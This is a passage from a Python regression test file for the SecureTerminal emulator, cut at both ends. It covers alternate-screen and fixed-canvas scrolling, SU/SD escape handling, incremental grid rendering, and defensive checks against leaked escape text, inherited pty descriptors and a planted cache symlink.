       '(mode 0o%o)' % _mode)
    _tsec.shutdown()
finally:
    del os.environ['SECURE_TERMINAL_TRANSCRIPT_FILE']

# --- alt-screen viewport pins to the TOP (row 0 stays visible) -----------------
# A full-screen program on the alternate screen owns a fixed canvas with no scrollback:
# its row 0 is the TOP of its screen and must stay visible. When the grid is TALLER than
# the viewport (a scroll range exists), the OLD code followed the tail and scrolled that
# row 0 off the top -- the bug that rendered the altscreen-tui comparison shot as an empty
# terminal (its payload draws a single line at row 0). Force the scroll range: enter the
# alt screen, grow the pyte grid past the viewport, put content at row 0, and assert the
# view is pinned to the TOP (row 0 visible, scrollbar at its minimum), not the tail. FAILS
# on the pre-fix follow-tail behaviour, so it is a real regression trip.
_avs = SecureTerminal(command='/bin/cat', tui=True)
_avs.resize(600, 300)                       # ~18-row viewport
_avs.show()
pump(60)
feed_output(_avs, b'\x1b[?1049h')           # enter the alternate screen
_avs._screen.resize(60, _avs._screen.columns)   # grid far taller than the viewport
feed_output(_avs, b'\x1b[2J\x1b[HTOP-ROW-CONTENT')   # content at row 0 of the tall grid
pump(60)
ok(_avs._alt_screen, 'alt-screen top-pin: on the alternate screen after the enter marker')
_avs_bar = _avs.verticalScrollBar()
ok(_avs_bar.maximum() > _avs_bar.minimum(),
   'alt-screen top-pin: the tall grid really does create a scroll range (else the test is vacuous)')
eq(_avs.firstVisibleBlock().blockNumber(), 0,
   'alt-screen top-pin: row 0 stays visible (the frame is not scrolled off the top)')
eq(_avs_bar.value(), _avs_bar.minimum(),
   'alt-screen top-pin: the view is pinned to the top, not the tail')
_avs.shutdown()

# --- primary (non-alt) full-screen grid with NO scrollback is a FIXED CANVAS ----------
# A full-screen program that renders in the NORMAL buffer (it never sends ?1049 -- e.g.
# Claude Code) takes the PRIMARY grid path, not the alt-screen path above. Its live grid is
# sized to fit the viewport and has no promoted scrollback, so it must never be vertically
# scrollable and its row 0 must stay visible. The OLD code kept AsNeeded + followed the tail
# here, so a spurious scroll range -- from an exact-fit fencepost, or (forced below) an
# advisory-banner inset that shrinks the visible area while the winsize is held stable --
# made the view scroll the program's OWN row 0 off the top (bug 2: the caret then drew a row
# low / at the bottom) and left a clickable scrollbar that jumped to the bottom (bug 3). The
# fix treats a no-scrollback primary grid as a fixed canvas (see _grid_fixed_canvas): bar
# forced off, view pinned to the top. The banner inset is the deterministic canary -- it
# forces the overflow on EVERY font (no dependence on inter-line leading, which Hack lacks).
_pfg = SecureTerminal(command='/bin/cat', tui=True)
_pfg.resize(700, 400)
_pfg.show()
pump(60)
feed_output(_pfg, b'\x1b[2J')                # cursor-address every row: no linefeed scroll,
_pfg_rows = _pfg._screen.lines              # so the document is ENTIRELY the live grid
for _pfg_r in range(1, _pfg_rows + 1):
    feed_output(_pfg, ('\x1b[%d;1Hrow%02d' % (_pfg_r, _pfg_r)).encode())
_pfg_caret = max(1, _pfg_rows - 6)
feed_output(_pfg, ('\x1b[%d;4H' % _pfg_caret).encode())      # caret on an input-like row
# Force the overflow the fix must absorb: reserve two rows of top viewport margin WITHOUT
# changing the winsize, so the live grid no longer fits the visible area. (The app's advisory
# banner is now a TRUE overlay reserving no pixels, so this drives the raw Qt margin directly --
# the fixed-canvas policy must still absorb any viewport shrink, font-independently.)
_pfg.setViewportMargins(0, _pfg.fontMetrics().lineSpacing() * 2, 0, 0)
feed_output(_pfg, ('\x1b[%d;4H' % _pfg_caret).encode())      # a redraw frame applies the policy
pump(80)
ok(not _pfg._alt_screen and _pfg.document().blockCount() <= _pfg._grid_rows,
   'fixed canvas: a normal-buffer full-screen grid with no promoted scrollback')
ok(_pfg.verticalScrollBarPolicy() == Qt.ScrollBarPolicy.ScrollBarAlwaysOff,
   'fixed canvas (bug 3): no vertical scrollbar on a no-scrollback grid, even when it overflows')
eq(_pfg.firstVisibleBlock().blockNumber(), 0,
   'fixed canvas (bug 2): row 0 stays visible -- the tail-follow does not scroll it off')
eq(_pfg._out_cursor.blockNumber(), _pfg._screen.cursor.y,
   'fixed canvas (bug 2): the caret anchors to the model cursor row, not the document bottom')
_pfg.shutdown()

# The SAME grid, once it has REAL scrollback (output past one screen), stays scrollable so
# history is reachable -- the fixed-canvas rule must not swallow a shell's scrollback.
_psb = SecureTerminal(command='/bin/cat', tui=True)
_psb.resize(700, 400)
_psb.show()
pump(60)
for _psb_i in range(_psb._screen.lines * 3):
    feed_output(_psb, ('scrollback line %03d\r\n' % _psb_i).encode())
feed_output(_psb, b'\x1b[1;1Hlive')
pump(80)
_psb_bar = _psb.verticalScrollBar()
ok(_psb.document().blockCount() > _psb._grid_rows
   and _psb.verticalScrollBarPolicy() == Qt.ScrollBarPolicy.ScrollBarAsNeeded
   and _psb_bar.maximum() > _psb_bar.minimum(),
   'real scrollback stays scrollable (AsNeeded, range > 0) -- the fix does not swallow history')
_psb.shutdown()

# --- SU / SD (CSI S / CSI T): pyte ships neither, so a full-screen program that scrolls
# a region to open space -- an editor does this on a paste/insert via DECSTBM + SD -- had
# its scroll SILENTLY DROPPED, corrupting the redraw (stale rows; the nano/Claude Code
# "paste doubles / leaves stale text" bug). _SafeHistoryScreen adds both, cursor-independent
# and margin-aware. FAILS on the pre-fix tree, where the SD/SU escape is a no-op.
_scr = SecureTerminal(command='/bin/cat', tui=True)
_scr.resize(700, 400)
_scr.show()
pump(60)


def _scr_row(t, y):
    row = t._screen.buffer[y]
    return ''.join(row[x].data for x in range(t._screen.columns)).rstrip()


def _scr_seed(t):
    feed_output(t, b'\x1b[2J\x1b[1;1HAAA\x1b[2;1HBBB\x1b[3;1HCCC')

# SD (CSI T), whole screen: content moves DOWN, blank rows appear at the top.
_scr_seed(_scr)
feed_output(_scr, b'\x1b[2T')                 # scroll down 2
pump(40)
ok(_scr_row(_scr, 0) == '' and _scr_row(_scr, 1) == '' and _scr_row(_scr, 2) == 'AAA'
   and _scr_row(_scr, 3) == 'BBB' and _scr_row(_scr, 4) == 'CCC',
   'SD (CSI T) scrolls the screen down: two blank rows at the top, content shifted down')

# SU (CSI S), whole screen: content moves UP, the top rows are lost.
_scr_seed(_scr)
feed_output(_scr, b'\x1b[1S')                 # scroll up 1
pump(40)
ok(_scr_row(_scr, 0) == 'BBB' and _scr_row(_scr, 1) == 'CCC' and _scr_row(_scr, 2) == '',
   'SU (CSI S) scrolls the screen up: top row lost, content shifted up')

# SD inside a DECSTBM region leaves rows OUTSIDE the region untouched (nano's real shape).
feed_output(_scr, b'\x1b[2J\x1b[1;1HTOP\x1b[2;1HR2\x1b[3;1HR3\x1b[4;1HR4\x1b[5;1HBOT')
feed_output(_scr, b'\x1b[2;4r')              # scroll region = rows 2..4 (1-indexed)
feed_output(_scr, b'\x1b[3T')                # SD by 3 within the region (clamped to its height)
pump(40)
ok(_scr_row(_scr, 0) == 'TOP' and _scr_row(_scr, 4) == 'BOT'
   and _scr_row(_scr, 1) == '' and _scr_row(_scr, 2) == '' and _scr_row(_scr, 3) == '',
   'SD honours the DECSTBM region: rows outside it are untouched, the region is cleared')

# CSI S / CSI T are dispatched by FINAL BYTE, so sequences that merely end in S/T must NOT
# scroll: CSI ? ... S is XTSMGRAPHICS (a sixel/ReGIS query, private) and a 5-parameter CSI T
# is XTHIMOUSE (highlight mouse tracking). Both must leave the grid untouched.
_scr_seed(_scr)
feed_output(_scr, b'\x1b[?2;1;0S')           # XTSMGRAPHICS geometry query, NOT SU
pump(40)
ok(_scr_row(_scr, 0) == 'AAA' and _scr_row(_scr, 1) == 'BBB' and _scr_row(_scr, 2) == 'CCC',
   'XTSMGRAPHICS (CSI ? ... S) is not treated as SU -- the grid is unchanged')
feed_output(_scr, b'\x1b[1;2;3;4;5T')        # XTHIMOUSE highlight tracking, NOT SD
pump(40)
ok(_scr_row(_scr, 0) == 'AAA' and _scr_row(_scr, 1) == 'BBB' and _scr_row(_scr, 2) == 'CCC',
   'XTHIMOUSE (5-parameter CSI T) is not treated as SD -- the grid is unchanged')
_scr.shutdown()

# --- SU/SD while PAGED into history must snap the view to the live bottom, else they mutate
# the live buffer under a stale history frame (history/live divergence). scroll_up/scroll_down
# are fork-added CSI handlers absent from pyte's Stream.events, so HistoryScreen.__getattribute__
# never wraps them with before_event -- the fix calls before_event() explicitly. FAILS on the
# pre-fix tree, where a SU/SD issued while paged leaves history.position < history.size.
_suh = SecureTerminal(command='/bin/cat', tui=True)
_suh.resize(700, 400)
_suh.show()
pump(60)
for _suh_i in range(_suh._screen.lines * 3):
    feed_output(_suh, ('history line %03d\r\n' % _suh_i).encode())
pump(60)


def _paged_su_sd_snaps(t, seq):
    scr = t._screen
    scr.prev_page()                                  # page the view UP into history
    paged = scr.history.position < scr.history.size  # precondition: the view IS paged
    feed_output(t, seq)                              # SU/SD arrives while paged
    pump(40)
    return paged and scr.history.position == scr.history.size


ok(_paged_su_sd_snaps(_suh, b'\x1b[1S'),
   'SU (CSI S) while paged into history snaps the view to the live bottom (no history/live divergence)')
ok(_paged_su_sd_snaps(_suh, b'\x1b[1T'),
   'SD (CSI T) while paged into history snaps the view to the live bottom (no history/live divergence)')
_suh.shutdown()

# --- cover three pre-existing defensive/dead-code branches (the coverage gate was a
#     pre-existing <100%, unrelated to the SU/SD work above; covered here so it reaches 100%) --
import secure_terminal.terminal as _covmod  # noqa: E402
import signal as _covsig  # noqa: E402
import tempfile as _covtmp  # noqa: E402
import shutil as _covsh  # noqa: E402

# _make_private_tolerant: the *args-handler branch (maxpos=None, no param cap) is unreachable via
# _install_private_tolerant_csi (every *args pyte handler is overridden or takes **kwargs), so
# exercise it directly -- a *args base keeps all params; a fixed-arity base truncates the excess.
_cov_seen = []
_covmod._make_private_tolerant(lambda self, *p: _cov_seen.append(p))(object(), 1, 2, 3, private=True)
eq(_cov_seen[-1], (1, 2, 3), '_make_private_tolerant: a *args handler keeps every param (maxpos=None)')
_covmod._make_private_tolerant(lambda self, a=None: _cov_seen.append(a))(object(), 7, 8, 9)
eq(_cov_seen[-1], 7, '_make_private_tolerant: a fixed-arity handler truncates excess params')

# _kill_pgrp_survivor: the deferred SIGKILL of a group still alive after the recheck is a
# defensive branch the ordinary terminate tests never reach. Drive it with _pid_start_time and
# os.killpg mocked so the recheck reports the group alive and the SIGKILL raises (also the except).
_cov_ksv = SecureTerminal(command='/bin/cat', tui=True)
_cov_ksv._pid_start_time = lambda pg: None          # cur is None -> not a pgid reuse -> proceed
_cov_kcalls = []
_cov_orig_killpg = _covmod.os.killpg


def _cov_fake_killpg(pg, sig):
    _cov_kcalls.append(sig)
    if sig == _covsig.SIGKILL:
        raise OSError('exited between the recheck and the kill')   # exercises the except: pass


_covmod.os.killpg = _cov_fake_killpg
try:
    _cov_ksv._kill_pgrp_survivor(2147480000, 'leader-start')
finally:
    _covmod.os.killpg = _cov_orig_killpg
ok(_covsig.SIGKILL in _cov_kcalls,
   '_kill_pgrp_survivor SIGKILLs a group still alive after the recheck (except-path tolerated)')
_cov_ksv.shutdown()

# cli_terminfo_dir: removing a symlink planted at the compiled-entry cache 's' dir (so tic does
# not write THROUGH the link) needs the cache-compile path AND a symlink present -- neither holds
# normally (the fresh build-time entry beside the source skips the cache block). Force it with a
# temp source (no compiled entry beside it -> not fresh) + a temp cache holding a planted 's'
# symlink; tic itself is stubbed (the tested branch runs before it).
_cov_ti_real = _covmod._terminfo_source()
if _cov_ti_real:
    _cov_orig_srcfn = _covmod._terminfo_source
    _cov_orig_run = _covmod.subprocess.run
    _cov_srcdir = _covtmp.mkdtemp()
    _cov_cache = _covtmp.mkdtemp()
    _cov_prev_xdg = os.environ.get('XDG_CACHE_HOME')
    try:
        _cov_src = os.path.join(_cov_srcdir, os.path.basename(_cov_ti_real))
        _covsh.copyfile(_cov_ti_real, _cov_src)         # valid source, no compiled s/ beside it
        _covmod._terminfo_source = lambda: _cov_src
        _covmod.subprocess.run = lambda *a, **k: None   # stub tic (the tested branch precedes it)
        os.environ['XDG_CACHE_HOME'] = _cov_cache
        _cov_s = os.path.join(_cov_cache, 'secure-terminal', 'terminfo', 's')
        os.makedirs(os.path.dirname(_cov_s), exist_ok=True)
        os.symlink('/nonexistent-poison', _cov_s)       # the planted symlink to be removed
        ok(os.path.islink(_cov_s), 'terminfo: precondition -- a symlink is planted at the cache s/ entry')
        _covmod.cli_terminfo_dir()
        ok(not os.path.islink(_cov_s),
           'cli_terminfo_dir unlinks a symlink planted at the cache s/ entry (no write-through)')
    finally:
        _covmod._terminfo_source = _cov_orig_srcfn
        _covmod.subprocess.run = _cov_orig_run
        if _cov_prev_xdg is None:
            os.environ.pop('XDG_CACHE_HOME', None)
        else:
            os.environ['XDG_CACHE_HOME'] = _cov_prev_xdg
        _covsh.rmtree(_cov_srcdir, ignore_errors=True)
        _covsh.rmtree(_cov_cache, ignore_errors=True)
else:
    ok(False, 'terminfo source is present (required test dependency, not a silent skip)')

# --- Incremental TUI grid render: same document as a full rebuild, but linear --
# A full-viewport 24-bit board has a DISTINCT truecolour in every cell, so the
# same-format run coalescing never fires and each row is ~one insertText per
# column. Re-rendering the WHOLE grid on every PTY read was then quadratic (the
# ~20s show-mode gradient-board render). The incremental renderer keeps every
# unchanged block, promotes scrolled-off rows to permanent scrollback, and
# re-renders only the changed rows -- so a row is drawn about once (linear) while
# producing a byte-identical document. The signature IS the rendered runs, so any
# theme / mode / marking / colour change forces a correct re-render (never stale).


def _distinct_board(cols, rows):
    """Bytes for a rows x cols board where every cell is a distinct truecolour
    upper-half-block, so no two adjacent cells share a format (no run coalescing
    -- the renderer's worst case, and the real gradient board's shape)."""
    block = '\u2580'                       # upper half block, ASCII-escaped
    out = []
    for y in range(rows):
        line = []
        for x in range(cols):
            line.append('\x1b[38;2;%d;%d;%dm\x1b[48;2;%d;%d;%dm%s'
                        % ((x * 7) % 256, (y * 11) % 256, (x + y) % 256,
                           (y * 13) % 256, (x * 5) % 256, (x * y) % 256, block))
        out.append(''.join(line) + '\x1b[0m')
    return ('\r\n'.join(out) + '\r\n').encode()


def _fmt_key(fmt):
    return (fmt.foreground().color().name(), fmt.background().color().name(),
            int(fmt.fontWeight()), fmt.fontUnderline())


def _doc_cells(term):
    """Every rendered character with its format (fg / bg / weight / underline), so
    two documents can be compared for identical CONTENT and IDENTICAL formatting --
    an incremental render that left a cell stale diverges here. In TUI grid mode the
    formats live in the block's _GridRow (the highlighter's layout formats are not
    on the char format), so read them from there; line mode reads the fragments."""
    doc = term.document()
    cells = []
    blk = doc.begin()
    while blk.isValid():
        data = blk.userData()
        if isinstance(data, _GR):
            base = blk.position()
            for start, length, fmt, _cp in data.runs:
                seg = QTextCursor(doc)
                seg.setPosition(base + start)
                seg.setPosition(base + start + length, QTextCursor.MoveMode.KeepAnchor)
                for ch in seg.selectedText():
                    cells.append((ch, _fmt_key(fmt)))
        else:
            it = blk.begin()
            while not it.atEnd():
                frag = it.fragment()
                for ch in frag.text():
                    cells.append((ch, _fmt_key(frag.charFormat())))
                it += 1
        cells.append(('\n', None))
        blk = blk.next()
    return cells


def _feed_render_chunks(term, data, chunks):
    """Feed `data` in `chunks` reads, rendering after each -- the shot-mode /
    progressive-draw path the incremental renderer has to keep linear."""
    n = len(data)
    step = max(1, n // chunks)
    i = 0
    while i < n:
        term._feed_stream(data[i:i + step])
        term._render_tui()
        i += step


def _show_grid(mode_markings_theme=(None, None)):
    _t = SecureTerminal(command='/bin/cat', tui=True)
    _t.apply_mode('show')
    _t.resize(1200, 700)
    _t.show()
    pump(60)
    _mk, _th = mode_markings_theme
    if _mk is not None:
        _t.apply_markings(_mk)
    if _th is not None and _th != _t._theme:
        _t.apply_theme(_th)
    return _t


# The reconcile-vs-rebuild EQUALITY tests below build two INDEPENDENT alt-screen
# widgets and require byte-identical documents. _alt_enter reclaims the vertical-
# scrollbar column from the LIVE (post-show) viewport width, so under load (CI
# parallelism) the two widgets' geometry settles at different moments -> different
# grid column counts -> a spurious document divergence unrelated to the reconcile
# ALGORITHM under test. Pin both widgets to ONE fixed grid AFTER alt-enter so the
# comparison is width-deterministic (the algorithm holds at any fixed size).
_ALT_PIN_COLS, _ALT_PIN_ROWS = 40, 12


def _pin_alt_grid(term):
    # Pin the size SOURCE: a late compositor resize would otherwise undo a one-time resize.
    term._tui_grid_size = lambda: (_ALT_PIN_COLS, _ALT_PIN_ROWS)
    term._sync_tui_size()


# 1. A fits-on-screen board drawn progressively over many reads renders to the
# SAME document (content + formats) as one full-rebuild render of the same bytes.
_ib = _show_grid()
_ibc = min(60, _ib._screen.columns)
_ibr = min(18, _ib._screen.lines - 2)
_ib_board = _distinct_board(_ibc, _ibr)
_feed_render_chunks(_ib, _ib_board, 12)
_ib_ref = _show_grid()
_ib_ref._feed_stream(_ib_board)
_ib_ref._render_tui()
eq(_doc_cells(_ib), _doc_cells(_ib_ref),
   'incremental progressive render == a single full rebuild (content + every format)')
_ib.shutdown()
_ib_ref.shutdown()

# 2. Linearity: each of the board's rows is inserted about once (plus a small
# re-render of the active tail), NOT re-inserted on every read. A full rebuild
# per read would insert many multiples of the row count. FAILS on the old code.
_orig_igr = SecureTerminal._insert_grid_row
_igr_calls = [0]


def _counting_igr(self, cursor, row, columns, cell_runs=None):
    _igr_calls[0] += 1
    return _orig_igr(self, cursor, row, columns, cell_runs)


SecureTerminal._insert_grid_row = _counting_igr
try:
    _pfg = _show_grid()
    _pfr = min(18, _pfg._screen.lines - 2)
    _feed_render_chunks(_pfg, _distinct_board(min(60, _pfg._screen.columns), _pfr), 12)
    _rowins = _igr_calls[0]
    _pfg.shutdown()
finally:
    SecureTerminal._insert_grid_row = _orig_igr
ok(_rowins < 3 * _pfr,
   'incremental grid inserts each row ~once (%d inserts for %d rows over 12 reads), '
   'not once per read' % (_rowins, _pfr))

# 3. Scroll flood (3 screens): the incremental render, promoting scrolled-off
# rows to permanent scrollback, is byte-identical to a full rebuild, and keeps
# the live grid bounded to ~one screen even as the document grows.
_fl = _show_grid()
_flr = _fl._screen.lines
_fl_flood = _distinct_board(min(50, _fl._screen.columns), _flr * 3)
_feed_render_chunks(_fl, _fl_flood, 20)
_fl_ref = _show_grid()
_fl_ref._feed_stream(_fl_flood)
_fl_ref._render_tui()
eq(_doc_cells(_fl), _doc_cells(_fl_ref),
   'incremental scroll flood == full rebuild (promoted scrollback rows byte-identical)')
ok(_fl._grid_rows <= _flr + 1,
   'scroll flood keeps the live grid bounded (rows promoted to permanent scrollback)')
ok(_fl.document().blockCount() > _flr + 1,
   'scroll flood grew the document past one screen (scrollback retained)')
_fl.shutdown()
_fl_ref.shutdown()

# 4. Fallback: rows that scroll into history without having been rendered as
# leading grid blocks (many lines fed with NO render between) take the correct
# full-rebuild path.
_fb = SecureTerminal(command='/bin/cat', tui=True)
_fb.apply_mode('show')
_fb.resize(700, 300)
_fb.show()
pump(40)
for _k in range(_fb._screen.lines * 2):
    _fb._feed_stream(('fb-row-%02d\r\n' % _k).encode())        # NO render between feeds
_fb._render_tui()                                              # one render -> fallback
ok('fb-row-%02d' % (_fb._screen.lines * 2 - 1) in _fb.toPlainText(),
   'fallback full rebuild renders the latest row')
ok('fb-row-00' in _fb.toPlainText(),
   'fallback full rebuild renders the scrolled-off history')
_fb.shutdown()

# BUDGET-1: a full-buffer reflow / mode-toggle replay must render IDENTICALLY to the live
# per-read path. feed_line_edits' anti-flood work budget is per-CALL; the live reader feeds
# <=_PTY_READ_MAX per os.read (fresh budget each), but a reflow replays the WHOLE retained
# _raw. A single-call replay exhausted that budget on early CHA cursor pads then SKIPPED the
# trailing CSI-K erase, so cleared text (a secret) REAPPEARED after a resize / mode-toggle.
_bud = SecureTerminal(command='/bin/cat')            # CLI line mode, line_edits default on
feed_output(_bud, b'\x1b[40G#\n' * 14000 + b'SECRET\r\x1b[K')   # 14000 pads > one budget
_bud_live = _doc_cells(_bud)
ok('SECRET' not in _bud.transcript_text(),
   'BUDGET-1 setup: the live per-read path erases the CSI-K SECRET line')
_bud._rerender(full=True)                             # one-shot replay over the whole retained _raw
_bud._flush_paint()
eq(_doc_cells(_bud), _bud_live,
   'BUDGET-1: reflow replay renders identically to the live read path (fresh budget per piece)')
ok('SECRET' not in _bud.transcript_text(),
   'BUDGET-1: the CSI-K-erased SECRET does not reappear after a full-buffer replay')
_bud.shutdown()

# BUDGET-2: the chunked replay must not LEAK an unterminated / over-cap escape as visible
# text. TUI mode stores _raw UNSTRIPPED, so a switch to CLI replays it through the line
# renderer; the replay must carry a split escape via feed_chunk_carry's O(1) discard (NOT
# split_trailing_escape, whose 4096 cap drops an over-cap carry so the next piece begins
# mid-body with no ESC introducer and the body renders as text -- the over-cap bypass class).
_lk = SecureTerminal(command='/bin/cat', tui=True)
feed_output(_lk, b'\x1b]0;' + b'SECRETPAYLOAD' * 6000)   # ~78KB unterminated OSC (> _PTY_READ_MAX)
_lk.apply_tui(False)                                     # -> CLI re-render replays the retained _raw
ok('SECRETPAYLOAD' not in _lk.transcript_text(),
   'BUDGET-2: an unterminated over-cap escape in _raw does not leak as text on a CLI re-render')
_lk.shutdown()

# BUDGET-3: a re-render whose retained _raw ENDS in a small (sub-cap) incomplete escape must
# flush that trailing carry (feed_line_edits strips the dangling introducer) without leaking it.
_lc = SecureTerminal(command='/bin/cat', tui=True)
feed_output(_lc, b'hello\x1b]0;CARRYLEAK')                 # _raw ends mid-OSC (incomplete, sub-cap)
_lc.apply_tui(False)                                       # -> CLI re-render replays _raw
ok('CARRYLEAK' not in _lc.transcript_text() and 'hello' in _lc.transcript_text(),
   'BUDGET-3: a trailing incomplete escape in _raw is stripped (not leaked) on a CLI re-render')
_lc.shutdown()

# CLOEXEC: the pty master fd must be close-on-exec, so a LATER tab's forked shell cannot
# inherit it -- else a program in that tab could scan /proc/self/fd and read another tab's
# output or inject keystrokes into it (a cross-tab isolation break). pty.fork()'s master is
# inheritable by default; _start must clear it.
_cx = SecureTerminal(command='/bin/cat')
ok(os.get_inheritable(_cx._fd) is False,
   'CLOEXEC: the pty master fd is close-on-exec (a later tab child cannot inherit it)')
_cx.close()

# 5. A row mutated AND scrolled off within a single un-rendered read is NOT
# promoted from its now-stale block: the signature recheck fails, so the frame
# takes the full-rebuild fallback and shows the NEW content.
_mu = SecureTerminal(command='/bin/cat', tui=True)
_mu.apply_mode('show')
_mu.resize(700, 300)
_mu.show()
pump(40)
_mu._feed_stream(b'\x1b[1;1HORIG-TOP\r\nsecond\r\n')
_mu._render_tui()                                    # ORIG-TOP rendered as grid row 0
_mu._feed_stream(b'\x1b[1;1HNEWTOP-X' + b'\r\n' * (_mu._screen.lines + 2))
_mu._render_tui()
ok('NEWTOP-X' in _mu.toPlainText(),
   'a row mutated then scrolled within one read renders its NEW content (fallback)')
ok('ORIG-TOP' not in _mu.toPlainText(),
   'the stale pre-mutation row content is not kept')
_mu.shutdown()

# 6. Drift-proof: an incremental re-render after a markings + theme change equals
# a fresh full build already in that final state -- no cell keeps a stale format,
# because the per-row signature is the rendered runs themselves.
_drb = _distinct_board(30, 8)
_A = _show_grid((False, 'dark'))
_A._feed_stream(_drb)
_A._render_tui()
_A.apply_markings(True)                              # cache clear -> incremental re-render
_A.apply_theme('light')                              # cache clear -> incremental re-render
_B = _show_grid((True, 'light'))                     # the final state, up front
_B._feed_stream(_drb)
_B._render_tui()                                      # a single full build
eq(_doc_cells(_A), _doc_cells(_B),
   'incremental re-render after markings+theme change == a fresh full build (no stale formats)')
_A.shutdown()
_B.shutdown()

# 7. A no-change re-render is a near-noop: nothing is deleted or appended (the
# empty-append and no-delete branches), and the content is preserved.
_nc = SecureTerminal(command='/bin/cat', tui=True)
_nc.apply_mode('show')
_nc.resize(700, 300)
_nc.show()
pump(40)
_nc._feed_stream(b'\x1b[1;1Hstable-row')
_nc._render_tui()
_nc_bc = _nc.document().blockCount()
_nc._render_tui()                                    # identical state -> no delete, no append
eq(_nc.document().blockCount(), _nc_bc,
   'a no-change re-render neither deletes nor appends grid blocks')
ok('stable-row' in _nc.toPlainText(), 'a no-change re-render preserves content')
_nc.shutdown()

# 8. The grid shrinks when output clears to fewer rows: the divergent-tail delete
# removes the now-absent trailing blocks (target shorter than the live grid).
_sk = SecureTerminal(command='/bin/cat', tui=True)
_sk.apply_mode('show')
_sk.resize(700, 300)
_sk.show()
pump(40)
_sk._feed_stream(b'\x1b[1;1Hr1\r\nr2\r\nr3\r\nr4\r\nr5')
_sk._render_tui()
_sk_tall = _sk.document().blockCount()
_sk._feed_stream(b'\x1b[2J\x1b[1;1Hjust-one')        # clear -> a single short row
_sk._render_tui()
ok(_sk.document().blockCount() < _sk_tall,
   'incremental render shrinks the grid when output clears to fewer rows')
ok(_sk.toPlainText().strip().endswith('just-one'),
   'the shrunk grid ends at the new short content')
_sk.shutdown()

# 9. Alt screen reconciles incrementally too: a full-screen program repainting
# one row updates that row and keeps the rest, with a correct frame. Driven via
# the real read path (feed_output) so the alternate-screen state is tracked.
_alt = SecureTerminal(command='/bin/cat', tui=True)
_alt.apply_mode('show')
_alt.resize(700, 300)
_alt.show()
pump(40)
feed_output(_alt, b'\x1b[?1049h')                    # enter the alternate screen
feed_output(_alt, b'\x1b[2J\x1b[1;1HALT-A\x1b[2;1HALT-B\x1b[3;1HALT-C')
_alt._render_tui()
ok(_alt._alt_screen and 'ALT-A' in _alt.toPlainText() and 'ALT-C' in _alt.toPlainText(),
   'alt-screen incremental: the initial frame is rendered')
feed_output(_alt, b'\x1b[2;1HALT-XYZ')               # repaint only row 2
_alt._render_tui()
_alt_txt = _alt.toPlainText()
ok('ALT-XYZ' in _alt_txt and 'ALT-A' in _alt_txt and 'ALT-C' in _alt_txt,
   'alt-screen incremental: a one-row repaint updates that row and keeps the others')
ok('ALT-B' not in _alt_txt, 'alt-screen incremental: the old row content is gone')
_alt.shutdown()

# 10. A scrollback cap smaller than one screen prunes the oldest grid blocks: the
# incremental model keeps only the surviving trailing rows in step, so the next
# delete never computes a negative start (no crash, model stays consistent).
_capt = SecureTerminal(command='/bin/cat', tui=True)
_capt.apply_mode('show')
_capt.apply_scrollback(4)
_capt.resize(700, 400)
_capt.show()
pump(40)
for _k in range(_capt._screen.lines):
    _capt._feed_stream(('cap-%02d\r\n' % _k).encode())
    _capt._render_tui()
ok(_capt.document().blockCount() >= 1 and _capt._grid_rows <= _capt.document().blockCount(),
   'a tiny scrollback cap keeps the incremental grid render consistent (no crash)')
eq(len(_capt._grid_row_sig), _capt._grid_rows,
   'the incremental model tracks exactly the surviving grid blocks under a tiny cap')
_capt.shutdown()

# 11. The trailing-blank trim tests the RENDERED glyph, not cell.data.strip(): a
# lone U+00A0 (str.strip() drops it as whitespace) renders as a visible MARKED
# placeholder, so its row below the cursor must be kept, never trimmed away and
# hidden. FAILS on the old str.strip() trim.
_tr = SecureTerminal(command='/bin/cat', tui=True)
_tr.apply_mode('show')
_tr.resize(700, 400)
_tr.show()
pump(40)
# draw a marked non-breaking space at screen row 6, then move the cursor UP to row 2
_tr._feed_stream('\x1b[1;1Htop\x1b[6;1H\u00a0\x1b[2;1H'.encode())
_tr._render_tui()
ok(_tr._grid_rows >= 6,
   'a marked space (U+00A0) below the cursor keeps its row (rendered-glyph trim, not strip())')
_tr.shutdown()

# 12. Scrollback tracking holds already-rendered history rows BY REFERENCE, not by
# id(): Python can recycle an evicted row's id for a new object, so an id-only set
# could mistake a genuinely new scrolled row for one already rendered and DROP it.
# _new_history_rows compares by identity against the held _top_rows. (ai-review)
_ir = SecureTerminal(command='/bin/cat', tui=True)
_ir.apply_mode('show')
_ir.resize(700, 300)
_ir.show()
pump(40)
_r1, _r2, _r3 = {'r': 1}, {'r': 2}, {'r': 3}
_ir._top_rows = [_r1, _r2]                          # already rendered as scrollback
eq(_ir._new_history_rows([_r1, _r2, _r3]), [_r3],
   'only the genuinely new (by identity) history row counts as new')
_r2b = {'r': 2}                                     # value-equal to _r2, different object
_new = _ir._new_history_rows([_r1, _r2b])
ok(len(_new) == 1 and _new[0] is _r2b,
   'a different object is new even when value-equal (identity, not value, comparison)')
# after a real render _top_rows holds the history rows by reference (so their ids
# cannot be recycled), not a set of ints
for _k in range(_ir._screen.lines + 3):
    _ir._feed_stream(('href-%02d\r\n' % _k).encode())
_ir._render_tui()
_htop = list(_ir._screen.history.top)
ok(_htop and all(any(_h is _t for _t in _ir._top_rows) for _h in _htop[-3:]),
   'after a render _top_rows holds the current history rows by reference')
_ir.shutdown()

# 13. Lowering the scrollback cap below the live-grid size prunes leading blocks
# immediately (setMaximumBlockCount), which would desync the incremental grid
# model (grid_rows / ids / sigs) from the document and let the next _delete_grid
# operate on a stale count. apply_scrollback resyncs the grid view, so the model
# stays aligned and output keeps rendering. (ai-review)
_sb = SecureTerminal(command='/bin/cat', tui=True)
_sb.apply_mode('show')
_sb.resize(700, 400)
_sb.show()
pump(40)
for _k in range(_sb._screen.lines):                 # fill a full grid of content
    _sb._feed_stream(('sbrow-%02d\r\n' % _k).encode())
_sb._render_tui()
ok(_sb._grid_rows > 3, 'a full grid rendered before lowering the scrollback cap')
_sb.apply_scrollback(3)                             # lower the cap BELOW the grid size
ok(_sb.document().blockCount() >= 1,
   'lowering the scrollback cap below the grid does not wipe the document')
eq(len(_sb._grid_row_sig), _sb._grid_rows,
   'the incremental model sigs stay aligned after a cap reduction')
eq(len(_sb._grid_row_ids), _sb._grid_rows,
   'the incremental model ids stay aligned after a cap reduction')
ok(_sb._grid_rows <= _sb.document().blockCount(),
   'grid_rows stays within the pruned document after a cap reduction')
_sb._feed_stream(b'past-cap-row\r\n')               # more output after the cap change
_sb._render_tui()                                   # must not crash on a stale model
ok('past-cap-row' in _sb.toPlainText(),
   'output after a cap reduction still renders (grid model resynced)')
_sb.shutdown()

# 14. Box mode is bounded in row-inserts too, not only show mode (#2): the
# incremental reconcile is mode-independent, so a distinct board fed progressively
